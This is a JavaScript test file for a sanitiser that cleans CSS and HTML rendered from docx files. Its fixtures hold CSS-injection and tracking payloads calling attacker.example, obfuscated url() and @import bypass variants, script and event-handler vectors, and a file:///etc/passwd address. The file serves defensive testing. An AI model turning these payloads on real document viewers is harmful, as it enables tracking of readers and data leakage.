import { test } from 'node:test'
import assert from 'node:assert/strict'
import { cleanCss, isLocalUrl, isInlineUrl, cleanRenderedDocx } from './pdf-pages-docx-safety.js'

test('local addresses: data: and blob: for CSS, plus #fragments for links', () => {
  for (const url of ['data:font/woff2;base64,AAAA', ' DATA:image/png;base64,AA ', 'blob:https://example.org/0b7c', 'da\nta:image/png,x', '\u0001data:x']) {
    assert.equal(isInlineUrl(url), true, url)
    assert.equal(isLocalUrl(url), true, url)
  }
  assert.equal(isLocalUrl('#_Toc1'), true)
  assert.equal(isInlineUrl('#_Toc1'), false, 'a fragment in CSS would load the page itself')
  for (const url of ['https://attacker.example/x', '//attacker.example/x', 'http:data:x', 'x.png', '', 'javascript:alert(1)', 'about:blank', 'file:///etc/passwd']) {
    assert.equal(isLocalUrl(url), false, url)
    assert.equal(isInlineUrl(url), false, url)
  }
})

test('cleanCss keeps ordinary docx-preview styles, embedded fonts and pictures as they are', () => {
  const css = [
    '.docx-wrapper { background: gray; padding: 30px; }',
    'section.docx { box-sizing: border-box; display: flex; flex-flow: column nowrap; }',
    '@font-face { font-family: "Calibri"; src: url(data:font/woff2;base64,d09GMgABAAAA) format("woff2"); font-weight: bold; }',
    'p.docx_heading1 { color: #2F5496; font-family: "Calibri Light", sans-serif; }',
    ':root { --docx-numbering-bullet: url("data:image/png;base64,iVBORw0KGgo="); }',
    'span.x { background-image: URL(  blob:https://example.org/id  ); }',
    '@media print { .docx { box-shadow: none } }',
    'p::before { content: "url(https://example.org/not-a-request)"; }',
  ].join('\n')
  assert.equal(cleanCss(css), css)
  assert.equal(cleanCss(''), '')
  assert.equal(cleanCss(undefined), '')
})

test('cleanCss takes out url() with an outside address, however it is written', () => {
  const cases = {
    'background-image:url(https://attacker.example/a)': 'background-image: none ',
    'background-image: url( "https://attacker.example/a" )': 'background-image:  none ',
    "background-image:url('//attacker.example/a')": 'background-image: none ',
    'background-image:URL(https://attacker.example/a)': 'background-image: none ',
    'background-image:u\\72l(https://attacker.example/a)': 'background-image: none ',
    'background-image:\\75 rl(https://attacker.example/a)': 'background-image: none ',
    'background-image:url(\\68 ttps://attacker.example/a)': 'background-image: none ',
    'background-image:url(relative.png)': 'background-image: none ',
    'background-image:url()': 'background-image: none ',
    'background-image:url(#x)': 'background-image: none ',
    'background-image:url(https://attacker.example/a"b)': 'background-image: none ',
    'background-image:url(https://attacker.example/a': 'background-image: none ',
    'list-style: <!--url(https://attacker.example/a)': 'list-style: <!-- none ',
    'cursor: url(https://attacker.example/c.cur), auto': 'cursor:  none , auto',
  }
  for (const [input, want] of Object.entries(cases)) assert.equal(cleanCss(input), want, input)
})

test('cleanCss stops the CSS injections found in crafted styles.xml files', () => {
  // A font name and a colour copied from styles.xml into a docx-preview style sheet.
  const font = 'span.docx_beacon {\r\n  font-family: x;}*{background-image:url(https://attacker.example/opened)};\r\n}\r\n'
  assert.equal(cleanCss(font), 'span.docx_beacon {\r\n  font-family: x;}*{background-image: none };\r\n}\r\n')
  const colour = 'span.docx_tint {\r\n  color: #000;}*{background-image:url(https://attacker.example/color)}.z{a:b;\r\n}\r\n'
  assert.doesNotMatch(cleanCss(colour), /attacker/)
  // @font-face with unicode-range could tell which characters a page uses.
  const fontFace = '@font-face{font-family:spy;src:url(https://attacker.example/?A);unicode-range:U+0041}'
  assert.equal(cleanCss(fontFace), '@font-face{font-family:spy;src: none ;unicode-range:U+0041}')
})

test('cleanCss removes @import and the functions that take addresses as plain strings', () => {
  assert.equal(cleanCss('@import "https://attacker.example/a.css"; p { color: red }'), '  p { color: red }')
  assert.equal(cleanCss('@IMPORT url(https://attacker.example/a.css) screen;p{}'), ' p{}')
  assert.equal(cleanCss('@\\69mport \'https://attacker.example/a.css\';'), ' ')
  assert.equal(cleanCss('@media screen { @import "x.css"; p { color: red } }'), '@media screen {   p { color: red } }')
  assert.equal(cleanCss('background: image-set("https://attacker.example/a.png" 1x, "b.png" 2x) no-repeat'), 'background:  none  no-repeat')
  assert.equal(cleanCss('background: -webkit-image-set(url(https://attacker.example/a.png) 1x)'), 'background:  none ')
  assert.equal(cleanCss('background: image("https://attacker.example/a.png")'), 'background:  none ')
  assert.equal(cleanCss('background: src("https://attacker.example/a.png")'), 'background:  none ')
  assert.equal(cleanCss('background: cross-fade(url(a.png) 50%, url(b.png))'), 'background:  none ')
  // A ')' inside a string does not end the removed function early.
  assert.equal(cleanCss('background: image-set("a)b" 1x) red'), 'background:  none  red')
})

test('cleanCss cannot be fooled by comments, escapes or text joined after a removal', () => {
  // A comment splits a name, as in browsers: u rl( is not a url().
  assert.equal(cleanCss('background:u/**/rl(https://attacker.example/a)'), 'background:u rl(https://attacker.example/a)')
  // Removing the @import must not join "u" and "rl(" into a new url(.
  assert.equal(cleanCss('background:u@import x;rl(https://attacker.example/a)'), 'background:u rl(https://attacker.example/a)')
  // An escaped "(" makes the name "url(", which is not a function.
  assert.equal(cleanCss('a:url\\28 https://attacker.example/a)'), 'a:url\\28 https://attacker.example/a)')
  // Names that only end in url are other functions.
  assert.equal(cleanCss('a:x-url(https://attacker.example/a) 1url(b)'), 'a:x-url(https://attacker.example/a) 1url(b)')
  // A url() inside a string is text, not a request.
  assert.equal(cleanCss('content:"\\"url(https://attacker.example/a)"'), 'content:"\\"url(https://attacker.example/a)"')
  // Whatever comes out is stable: cleaning it again changes nothing.
  for (const css of ['@import "a" ; u@import b;rl(c) url(d) /* x */ image-set("e")', '<!--url(x)-->url(y)', '\\75\\72\\6c(https://attacker.example/a)']) {
    const once = cleanCss(css)
    assert.equal(cleanCss(once), once, css)
    assert.doesNotMatch(once, /\burl\(\s*["']?(?!data:|blob:)/i, css)
  }
})

test('cleanCss copes with large embedded fonts quickly', () => {
  const font = `@font-face { font-family: Big; src: url(data:font/ttf;base64,${'A'.repeat(4_000_000)}); }`
  const started = Date.now()
  assert.equal(cleanCss(font), font)
  assert.ok(Date.now() - started < 2000, 'a 4 MB style sheet is cleaned in well under two seconds')
})

/** The small part of the DOM API that cleanRenderedDocx() uses. */
class FakeElement {
  constructor(localName, attrs = {}, children = [], text = '') {
    this.localName = localName
    this.attrs = new Map(Object.entries(attrs))
    this.children = []
    this.parent = null
    this.textContent = text
    for (const child of children) this.append(child)
  }

  append(child) {
    child.parent = this
    this.children.push(child)
    return this
  }

  remove() {
    if (!this.parent) return
    this.parent.children = this.parent.children.filter(c => c !== this)
    this.parent = null
  }

  querySelectorAll(selector) {
    assert.equal(selector, '*')
    const out = []
    const walk = (el) => { for (const child of el.children) { out.push(child); walk(child) } }
    walk(this)
    return out
  }

  getAttributeNames() { return [...this.attrs.keys()] }
  getAttribute(name) { return this.attrs.has(name) ? this.attrs.get(name) : null }
  setAttribute(name, value) { this.attrs.set(name, String(value)) }
  removeAttribute(name) { this.attrs.delete(name) }
  find(name) { return this.querySelectorAll('*').find(el => el.localName === name) }
}

test('cleanRenderedDocx removes what can run script or load an outside address', () => {
  const E = (name, attrs, children, text) => new FakeElement(name, attrs, children, text)
  const style = E('style', {}, [], 'p{color:red} *{background:url(https://attacker.example/s)} @font-face{src:url(data:font/ttf;base64,AA)}')
  const root = E('div', {}, [
    style,
    E('section', { class: 'docx', style: 'padding: 72pt; background-image: url(https://attacker.example/b)' }, [
      E('article', {}, [
        E('iframe', { srcdoc: '<script>parent.document.title = 1</script>' }),
        E('p', { class: 'docx_normal', onclick: 'alert(1)', ONMOUSEOVER: 'x()' }, [
          E('a', { href: 'https://example.org/report' }),
          E('a', { href: '#_Toc1' }),
          E('img', { src: 'data:image/png;base64,AA', srcset: 'https://attacker.example/i 2x', onerror: 'alert(1)' }),
          E('img', { src: 'https://attacker.example/i.png' }),
          E('script', {}, [], 'alert(1)'),
          E('object', { data: 'https://attacker.example/o' }),
        ]),
        E('svg', { style: 'width:20pt;height:20pt;background-image:url(https://attacker.example/vml-beacon.gif)' }, [
          E('rect', { fill: 'url(https://attacker.example/paint.svg#p)', stroke: '#000000', width: '100%' }, [
            E('set', { attributeName: 'href', to: 'javascript:alert(1)' }),
          ]),
          E('image', { 'xlink:href': 'https://attacker.example/v.png', width: '100%' }),
          E('image', { href: 'data:image/png;base64,AA' }),
          E('foreignObject', { width: '100%' }, [E('p', { style: 'color: red' })]),
        ]),
      ]),
    ]),
  ])
  const report = cleanRenderedDocx(root)
  const all = root.querySelectorAll('*')
  assert.deepEqual(all.filter(el => ['iframe', 'script', 'object', 'set'].includes(el.localName)), [], 'blocked elements are gone')
  assert.equal(root.find('section').getAttribute('style'), 'padding: 72pt; background-image:  none ')
  assert.equal(style.textContent, 'p{color:red} *{background: none } @font-face{src:url(data:font/ttf;base64,AA)}')
  const p = root.find('p')
  assert.deepEqual(p.getAttributeNames(), ['class'], 'event handlers are removed, whatever their case')
  const [external, bookmark] = all.filter(el => el.localName === 'a')
  assert.equal(external.getAttribute('href'), null, 'outside links are removed')
  assert.equal(bookmark.getAttribute('href'), '#_Toc1', 'links inside the document stay')
  const [embedded, remote] = all.filter(el => el.localName === 'img')
  assert.deepEqual(embedded.getAttributeNames(), ['src'], 'the embedded picture keeps its data: address; srcset and onerror go')
  assert.equal(remote.getAttribute('src'), null)
  const svg = root.find('svg')
  assert.equal(svg.getAttribute('style'), 'width:20pt;height:20pt;background-image: none ')
  assert.equal(root.find('rect').getAttribute('fill'), ' none ')
  assert.equal(root.find('rect').getAttribute('stroke'), '#000000')
  const [vmlOutside, vmlInside] = all.filter(el => el.localName === 'image')
  assert.equal(vmlOutside.getAttribute('xlink:href'), null)
  assert.equal(vmlInside.getAttribute('href'), 'data:image/png;base64,AA')
  assert.equal(root.find('foreignObject').children[0].getAttribute('style'), 'color: red')
  // Attributes: two handlers on <p>, the outside link, srcset and onerror, the outside picture
  // and the VML picture's xlink:href. Styles: the sheet, the section, the svg and the fill.
  assert.deepEqual(report, { elements: 4, attributes: 7, styles: 4 })
})

test('cleanRenderedDocx leaves a clean rendering untouched', () => {
  const root = new FakeElement('div', {}, [
    new FakeElement('style', {}, [], '.docx p { margin: 0 }'),
    new FakeElement('section', { class: 'docx', style: 'width: 595pt' }, [new FakeElement('p', { class: 'docx_normal' })]),
  ])
  assert.deepEqual(cleanRenderedDocx(root), { elements: 0, attributes: 0, styles: 0 })
  assert.equal(root.querySelectorAll('*').length, 3)
})
